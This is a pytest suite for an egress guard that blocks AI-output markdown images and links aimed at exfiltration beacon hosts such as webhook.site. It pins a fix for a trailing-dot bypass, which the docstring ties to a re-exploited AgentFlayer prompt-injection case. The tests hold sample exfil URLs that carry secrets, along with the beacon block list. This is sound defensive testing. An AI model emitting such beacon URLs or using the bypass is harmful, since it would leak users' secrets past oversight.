"""The beacon block list must match a host by what DNS resolves, not by its spelling.

``_EXFIL_BEACON_HOSTS`` is the guard's one unconditional rule: the module docstring says a
URL pointing at any of those hosts is "treated as an exfil beacon regardless of render mode
— hard block", precisely because the AgentFlayer fix was re-exploited by reaching the same
collector through a host the filter did not recognize.

Host matching was a byte comparison against a list written without a trailing dot, so
``https://webhook.site./p`` — a fully qualified domain name that DNS resolves to the same
address, and that every HTTP client fetches — missed both the equality and the
``.endswith("." + beacon)`` suffix test. The verdict fell from BLOCKED to the generic
"external image" score, which does not block.

These tests pin the *equivalence class* rather than the one host that was reported: every
entry in the list, at the apex and on a subdomain, with and without the root dot. They also
pin the two ways a fix could go too far — the benign-host behaviour and the allowlist — so a
future change cannot buy beacon coverage by flagging everything.
"""

from __future__ import annotations

import pytest

from jataayu.core.threat import ThreatLevel
from jataayu.guards.egress import (
    _EXFIL_BEACON_HOSTS,
    EgressChannelGuard,
    EgressConfig,
    _normalize_host,
)


@pytest.fixture
def guard() -> EgressChannelGuard:
    return EgressChannelGuard()


# ---------------------------------------------------------------------------
# The defect: a trailing root dot must not weaken a beacon verdict
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("beacon", _EXFIL_BEACON_HOSTS)
def test_trailing_root_dot_still_blocks_every_beacon(guard, beacon):
    """The whole list, not just the host that happened to be reported.

    Parametrizing over ``_EXFIL_BEACON_HOSTS`` means adding a beacon to the list also adds
    its root-dot form to this suite, so the bypass cannot come back for a new entry.
    """
    plain = guard.check(f"![x](https://{beacon}/p)")
    # Assert the fixture is in the state the test assumes before asserting the fix.
    assert plain.blocked, f"{beacon} is expected to be a hard block in its plain form"

    dotted = guard.check(f"![x](https://{beacon}./p)")
    assert dotted.blocked, f"https://{beacon}./p bypassed the beacon block list"
    assert dotted.threat_level is ThreatLevel.BLOCKED
    assert dotted.risk_score == plain.risk_score, "the root dot changed the score"


@pytest.mark.parametrize("beacon", _EXFIL_BEACON_HOSTS)
def test_trailing_root_dot_on_a_subdomain_still_blocks(guard, beacon):
    """The suffix branch of the match, which is a separate code path from equality."""
    assert guard.check(f"![x](https://sub.{beacon}/p)").blocked
    assert guard.check(f"![x](https://sub.{beacon}./p)").blocked


def test_the_dot_does_not_depend_on_render_mode(guard):
    """The docstring claims a beacon blocks regardless of render mode; pin the dotted form."""
    for text in (
        "![x](https://webhook.site./p)",
        '<img src="https://webhook.site./p">',
        "[click](https://webhook.site./p)",
        "https://webhook.site./p",
    ):
        assert guard.check(text).blocked, f"not blocked: {text}"


def test_sanitize_removes_the_dotted_beacon_url():
    """``sanitize`` must drop the channel *because it is a beacon*.

    Written with ``flag_external_images=False`` deliberately. With the default True, this
    assertion passes even against the unfixed guard — not because the beacon rule fired,
    but because the generic "external image" rule produced a finding and ``sanitize``
    strips any finding. That is a test passing for the wrong reason: it would keep passing
    if the beacon list were deleted outright.

    Turning the external-image rule off removes the other reason this URL could be
    stripped, so only the beacon classification can satisfy it.
    """
    guard = EgressChannelGuard(EgressConfig(flag_external_images=False))
    # The control: a non-beacon external image is left alone in this configuration, so a
    # pass below cannot come from blanket stripping.
    benign = "look ![x](https://example.com/logo.png) here"
    assert guard.sanitize(benign) == benign

    out = guard.sanitize("look ![x](https://webhook.site./p) here")
    assert "webhook.site" not in out
    assert "[external image removed]" in out


# ---------------------------------------------------------------------------
# The inverse of the same missing normalization: the operator's own allowlist
# ---------------------------------------------------------------------------


def test_allowlisted_host_stays_allowlisted_with_a_root_dot():
    """The same bug pointed the other way: it *flagged* an operator's own CDN.

    ``allowed_domains`` is matched by the identical comparison, so ``mycdn.com.`` fell off
    the allowlist and a benign image was reported as an external-host channel.
    """
    guard = EgressChannelGuard(EgressConfig(allowed_domains=["mycdn.com"]))
    assert guard.check("![x](https://mycdn.com/logo.png)").threat_level is ThreatLevel.CLEAN
    assert guard.check("![x](https://mycdn.com./logo.png)").threat_level is ThreatLevel.CLEAN
    assert guard.check("![x](https://cdn.mycdn.com./logo.png)").threat_level is ThreatLevel.CLEAN


def test_allowlist_does_not_override_a_beacon_even_dotted():
    """Allowlisting a beacon must not buy it a pass — the docstring's lesson 2."""
    guard = EgressChannelGuard(EgressConfig(allowed_domains=["webhook.site"]))
    assert guard.check("![x](https://webhook.site./p)").blocked


def test_code_forge_exemption_survives_a_root_dot(guard):
    """The third consumer of the normalized host, so it is pinned too.

    Honest label: this one passes with and without the fix. ``github.com.`` misses the
    forge host set either way, and the fallthrough for a bare external link carrying no
    data is already CLEAN, so the dot changes no verdict here. It is kept as a forward
    invariant — the exemption now reads the same normalized host as the block list, and a
    future change to either must not split them — not as a pin on the reported defect.
    """
    slug = "project-frontierfinance-sidecar-slm"
    for host in ("github.com", "github.com."):
        r = guard.check(f"https://{host}/u/{slug}/issues/4")
        assert r.threat_level is ThreatLevel.CLEAN, f"{host} regressed the slug exemption"


# ---------------------------------------------------------------------------
# Anti-over-correction: these pass before AND after the fix, by design
# ---------------------------------------------------------------------------


def test_unrelated_external_hosts_are_not_promoted_to_blocked(guard):
    """Normalization must not turn "external" into "beacon"."""
    for url in (
        "https://example.com/logo.png",
        "https://example.com./logo.png",
        "https://docs.python.org/3/",
    ):
        assert not guard.check(f"![x]({url})").blocked, url


def test_a_host_merely_containing_a_beacon_name_is_not_a_beacon(guard):
    """Suffix matching must stay anchored on a label boundary."""
    for url in (
        "https://notwebhook.site/p",
        "https://webhook.site.evil.test/p",
        "https://webhook.site.evil.test./p",
    ):
        assert not guard.check(f"![x]({url})").blocked, url


def test_known_secret_detection_is_independent_of_host_spelling(guard):
    """The secret branch runs before the host branch; it was never the bypass."""
    r = guard.check("![x](https://webhook.site./p?d=SUPERSECRET)", context_secrets=["SUPERSECRET"])
    assert r.blocked
    assert r.risk_score == pytest.approx(0.97)


# ---------------------------------------------------------------------------
# The normalizer itself
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "raw,expected",
    [
        ("webhook.site", "webhook.site"),
        ("webhook.site.", "webhook.site"),
        ("WEBHOOK.SITE.", "webhook.site"),
        ("sub.webhook.site.", "sub.webhook.site"),
        (None, ""),
        ("", ""),
        # A doubled dot is not a valid name. Strip nothing rather than inventing a
        # host that the caller never wrote; it then simply fails every list match.
        ("webhook.site..", "webhook.site.."),
    ],
)
def test_normalize_host(raw, expected):
    assert _normalize_host(raw) == expected


def test_normalize_host_strips_only_one_root_label():
    """Guards against a ``rstrip('.')`` fix, which would also fold the malformed form."""
    assert _normalize_host("a.b..") == "a.b.."


# ---------------------------------------------------------------------------
# The side the earlier fix did not reach: the operator's own CONFIG entries
# ---------------------------------------------------------------------------


class TestAllowlistEntriesAreFoldedToo:
    """``_is_allowed`` compares a folded URL host against the *raw-ish* config tuple.

    ``_normalize_host``'s docstring says normalizing "once, here" is what keeps the three
    consumers of the value in agreement, and the section above pins the URL side: a root
    dot on ``https://mycdn.com./logo.png`` no longer knocks the operator's CDN off their
    own allowlist. That fixed the host arriving from the *wire*.

    It did not fix the host arriving from the *operator*. ``_allowed`` was built with
    ``d.lower().lstrip(".")``, which folds case and a leading dot (the documented
    ``.example.com`` suffix spelling) but not the trailing root label and not surrounding
    whitespace. So one question -- "is this host on the allowlist?" -- had two
    canonicalizations, and an operator who wrote their own CDN as the FQDN ``mycdn.com.``
    had the entry silently voided: every benign image on their own host came back as a
    non-allowlisted external channel at 0.55, with no error naming the unmatched entry.

    Fail-closed, so this over-blocks rather than letting anything out -- but it is exactly
    the utility collapse the allowlist exists to prevent, and it is invisible: the config
    loads, the guard runs, and the verdict is indistinguishable from having no allowlist.

    These tests pin the equivalence class on the config side, and pin the over-allow
    direction so a future fold cannot buy coverage by matching hosts nobody listed.
    """

    IMG = "![x](https://mycdn.com/logo.png)"

    @pytest.mark.parametrize(
        "entry",
        [
            "mycdn.com",
            "mycdn.com.",
            "MyCDN.com",
            "MyCDN.com.",
            " mycdn.com ",
            "\tmycdn.com\n",
            ".mycdn.com",
            ".mycdn.com.",
        ],
    )
    def test_every_spelling_of_the_same_entry_allowlists_the_host(self, entry):
        """All eight spellings name one host and must produce one verdict."""
        guard = EgressChannelGuard(EgressConfig(allowed_domains=[entry]))
        assert guard.check(self.IMG).threat_level is ThreatLevel.CLEAN

    @pytest.mark.parametrize("entry", ["mycdn.com", "mycdn.com.", " mycdn.com "])
    def test_dotted_url_and_dotted_entry_agree(self, entry):
        """Both sides folded: the cross product of spellings is one verdict."""
        guard = EgressChannelGuard(EgressConfig(allowed_domains=[entry]))
        for url in ("https://mycdn.com/logo.png", "https://mycdn.com./logo.png"):
            assert guard.check(f"![x]({url})").threat_level is ThreatLevel.CLEAN

    @pytest.mark.parametrize("entry", ["mycdn.com.", " mycdn.com "])
    def test_subdomain_of_a_dotted_entry_is_covered(self, entry):
        """Suffix matching needs the entry folded, or ``.endswith`` compares to junk."""
        guard = EgressChannelGuard(EgressConfig(allowed_domains=[entry]))
        assert guard.check("![x](https://img.mycdn.com/logo.png)").threat_level is ThreatLevel.CLEAN

    # -- over-allow controls: these must hold with and without the fix -------

    @pytest.mark.parametrize("entry", ["", " ", ".", "..", "   .  "])
    def test_a_blank_or_dot_only_entry_allowlists_nothing(self, entry):
        """The one failure an allowlist must never have: matching by accident.

        These entries fold to ``""``; ``host.endswith("." + "")`` is ``host.endswith(".")``
        and a folded host never ends in a dot, so the hole is latent rather than live --
        but it is pinned because a later change to either side could open it.
        """
        guard = EgressChannelGuard(EgressConfig(allowed_domains=[entry]))
        assert (
            guard.check("![x](https://evil.example/logo.png)").threat_level is not ThreatLevel.CLEAN
        )

    @pytest.mark.parametrize("host", ["notmycdn.com", "evilmycdn.com", "mycdn.com.evil.test"])
    def test_folding_does_not_widen_the_match(self, host):
        """A near-miss host is still external: no substring or prefix matching."""
        guard = EgressChannelGuard(EgressConfig(allowed_domains=["mycdn.com."]))
        assert guard.check(f"![x](https://{host}/logo.png)").threat_level is not ThreatLevel.CLEAN

    def test_a_dotted_allowlist_entry_still_cannot_rescue_a_beacon(self):
        """Beacon is checked before the allowlist and stays checked after the fold."""
        guard = EgressChannelGuard(EgressConfig(allowed_domains=["webhook.site."]))
        assert guard.check("![x](https://webhook.site/p)").blocked
        assert guard.check("![x](https://webhook.site./p)").blocked

    def test_a_dotted_allowlist_entry_still_flags_a_data_carrying_url(self):
        """Allowlisted-but-smuggling keeps its 0.60; the fold grants no extra trust."""
        guard = EgressChannelGuard(EgressConfig(allowed_domains=["mycdn.com."]))
        r = guard.check("![x](https://mycdn.com/l.png?d=" + "A" * 80 + ")")
        assert r.risk_score == pytest.approx(0.60)

    def test_a_non_string_entry_is_ignored_rather_than_raising(self):
        """A malformed entry must not take the guard down from inside a hot path.

        On the unfixed tree ``d.lower()`` raised ``AttributeError`` at construction. Loud
        beats silent, but a guard that cannot be constructed cannot guard, and the valid
        entries beside it are lost. The entry is dropped and the rest still work.
        """
        guard = EgressChannelGuard(EgressConfig(allowed_domains=[None, "mycdn.com"]))
        assert guard.check(self.IMG).threat_level is ThreatLevel.CLEAN
        assert guard.check("![x](https://evil.example/l.png)").threat_level is not ThreatLevel.CLEAN
